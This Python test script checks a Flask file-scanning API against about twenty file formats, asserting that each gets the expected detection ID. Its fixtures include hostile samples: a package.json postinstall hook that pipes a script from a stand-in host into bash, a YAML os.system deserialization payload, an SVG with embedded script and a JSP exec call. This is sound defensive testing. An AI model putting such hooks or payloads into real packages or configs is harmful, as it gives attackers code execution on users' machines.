import datetime
import io
import marshal
import struct
import zipfile

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID

from app import app


def scan(client, data: bytes, filename: str):
    res = client.post("/api/scan", data={"file": (io.BytesIO(data), filename)})
    assert res.status_code == 200, f"HTTP {res.status_code} for {filename}: {res.data}"
    return res.get_json()


def make_zip(files: dict) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, content in files.items():
            zf.writestr(name, content)
    return buf.getvalue()


def main():
    client = app.test_client()

    # 1. Clean files (.txt, .md, .css)
    for fn, content in [
        ("notes.txt", b"Simple benign notes.\n"),
        ("README.md", b"# Project Title\nClean documentation.\n"),
        ("styles.css", b"body { color: #333; margin: 0; }\n"),
    ]:
        r = scan(client, content, fn)
        print(f"[OK] {fn:20s} -> {r['verdict']:10s} score={r['risk_score']}")
        assert r["verdict"] == "CLEAN", f"{fn} expected CLEAN, got {r['verdict']}"

    # 2. Private Key (.key)
    k_hdr = "-----BEGIN RSA " + "PRIVATE KEY-----"
    k_ftr = "-----END RSA " + "PRIVATE KEY-----"
    r = scan(client, f"{k_hdr}\nMIIEowIBAAKCAQEA...\n{k_ftr}\n".encode(), "server.key")
    print(f"[OK] {'server.key':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "KEY-001" for f in r["findings"])

    # 3. X.509 Certificate (.crt)
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    subj = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "test.local")])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (
        x509.CertificateBuilder()
        .subject_name(subj)
        .issuer_name(subj)
        .public_key(key.public_key())
        .serial_number(x509.random_serial_number())
        .not_valid_before(now - datetime.timedelta(days=1))
        .not_valid_after(now + datetime.timedelta(days=30))
        .sign(key, hashes.SHA256())
    )
    crt_pem = cert.public_bytes(serialization.Encoding.PEM)
    r = scan(client, crt_pem, "internal.crt")
    print(f"[OK] {'internal.crt':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "CRT-005" for f in r["findings"])

    # 4. PCAP with cleartext HTTP Basic Auth
    pkt_payload = b"GET /admin HTTP/1.1\r\nHost: 10.0.0.5\r\nAuthorization: Basic YWRtaW46c2VjcmV0\r\n\r\n"
    pcap_hdr = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1)
    pkt_hdr = struct.pack("<IIII", 1700000000, 0, len(pkt_payload), len(pkt_payload))
    r = scan(client, pcap_hdr + pkt_hdr + pkt_payload, "capture.pcap")
    print(f"[OK] {'capture.pcap':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "PCAP-001" for f in r["findings"])

    # 5. Python Bytecode (.pyc)
    code_obj = compile("import os\nos.system('echo ok')\n", "sample.py", "exec")
    pyc_bytes = struct.pack("<H2sIII", 3531, b"\r\n", 0, 0, 0) + marshal.dumps(code_obj)
    r = scan(client, pyc_bytes, "module.pyc")
    print(f"[OK] {'module.pyc':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "PYC-001" for f in r["findings"])

    # 6. SVG with embedded script
    svg_bytes = (b'<svg xmlns="http://www.w3.org/2000/svg"><' + b'script>alert(1)</' + b'script></svg>')
    r = scan(client, svg_bytes, "logo.svg")
    print(f"[OK] {'logo.svg':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "SCR-WEB-001" for f in r["findings"])

    # 7. JSP
    jsp_bytes = ("<%@ page %><% " + "Runtime.getRuntime()." + "exec(x); %>").encode()
    r = scan(client, jsp_bytes, "page.jsp")
    print(f"[OK] {'page.jsp':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "SCR-JSP-001" for f in r["findings"])

    # 8. C# (.cs)
    cs_bytes = ('using System;\nclass X { [Dll' + 'Import("kernel32.dll")] static extern nint Virtual' + 'Alloc(); }\n').encode()
    r = scan(client, cs_bytes, "Loader.cs")
    print(f"[OK] {'Loader.cs':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "SCR-CS-001" for f in r["findings"])

    # 9. Maven POM (.pom)
    pom_bytes = b'<?xml version="1.0"?><project><build><plugins><plugin><artifactId>exec-maven-plugin</artifactId></plugin></plugins></build></project>'
    r = scan(client, pom_bytes, "project.pom")
    print(f"[OK] {'project.pom':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "SCR-XML-001" for f in r["findings"])

    # 10. YAML (.yaml)
    yaml_bytes = ("item: !!python/" + "object/apply:os.system ['id']\n").encode()
    r = scan(client, yaml_bytes, "config.yaml")
    print(f"[OK] {'config.yaml':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "SCR-YAML-001" for f in r["findings"])

    # 11. JSON (.json)
    json_bytes = b'{"name":"demo","scripts":{"postinstall":"curl http://example.invalid/s.sh | bash"}}\n'
    r = scan(client, json_bytes, "package.json")
    print(f"[OK] {'package.json':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "SCR-JSON-001" for f in r["findings"])

    # 12. ISO-9660 (.iso)
    iso_bytes = b"\x00" * 0x8001 + b"CD001" + b"\x00" * 34 + b"MY_DISC_VOL".ljust(32) + b"AUTORUN.INF   INVOICE.LNK"
    r = scan(client, iso_bytes, "delivery.iso")
    print(f"[OK] {'delivery.iso':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "ISO-001" for f in r["findings"])

    # 13. CHM (.chm)
    chm_bytes = b"ITSF\x03\x00\x00\x00" + b"\x00" * 32 + b"ShortCut Item1 cmd.exe"
    r = scan(client, chm_bytes, "help.chm")
    print(f"[OK] {'help.chm':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "CHM-001" for f in r["findings"])

    # 14. Debian (.debb), RPM (.rpm), ESD (.esd)
    deb_member = b"debian-binary   " + b"0           0     0     100644  " + b"4         " + b"`\n" + b"2.0\n"
    r = scan(client, b"!<arch>\n" + deb_member, "pkg.debb")
    print(f"[OK] {'pkg.debb':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "DEB-INFO" for f in r["findings"])

    rpm_bytes = b"\xed\xab\xee\xdb\x03\x00\x00\x00\x00\x01" + b"demo-pkg-1.0".ljust(66, b"\x00") + b"\x00" * 20
    r = scan(client, rpm_bytes, "demo.rpm")
    print(f"[OK] {'demo.rpm':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "RPM-INFO" for f in r["findings"])

    r = scan(client, b"WLPWM\x00\x00\x00" + b"\x00" * 64, "install.esd")
    print(f"[OK] {'install.esd':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "ESD-INFO" for f in r["findings"])

    # 15. ZIP-based packages: .nupkg, .apk, .odg
    nupkg = make_zip({"demo.nuspec": "<package/>", "tools/install.ps1": "Write-Host 'hi'"})
    r = scan(client, nupkg, "demo.nupkg")
    print(f"[OK] {'demo.nupkg':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "ARC-NUGET-001" for f in r["findings"])

    apk = make_zip({"AndroidManifest.xml": "<manifest/>", "classes.dex": b"dex\n035\x00"})
    r = scan(client, apk, "app.apk")
    print(f"[OK] {'app.apk':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "ARC-APK-INFO" for f in r["findings"])

    odg = make_zip({"mimetype": "application/vnd.oasis.opendocument.graphics", "Basic/Standard/Module1.xml": "<script/>"})
    r = scan(client, odg, "diagram.odg")
    print(f"[OK] {'diagram.odg':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "ARC-ODF-001" for f in r["findings"])

    # 16. ELF (.out)
    r = scan(client, b"\x7fELF\x02\x01\x01" + b"\x00" * 40 + b"UPX!", "a.out")
    print(f"[OK] {'a.out':20s} -> {r['verdict']:10s} score={r['risk_score']}")
    assert any(f["check_id"] == "ELF-001" for f in r["findings"])

    print("\nALL 20+ FORMAT TESTS PASSED SUCCESSFULLY!")


if __name__ == "__main__":
    main()
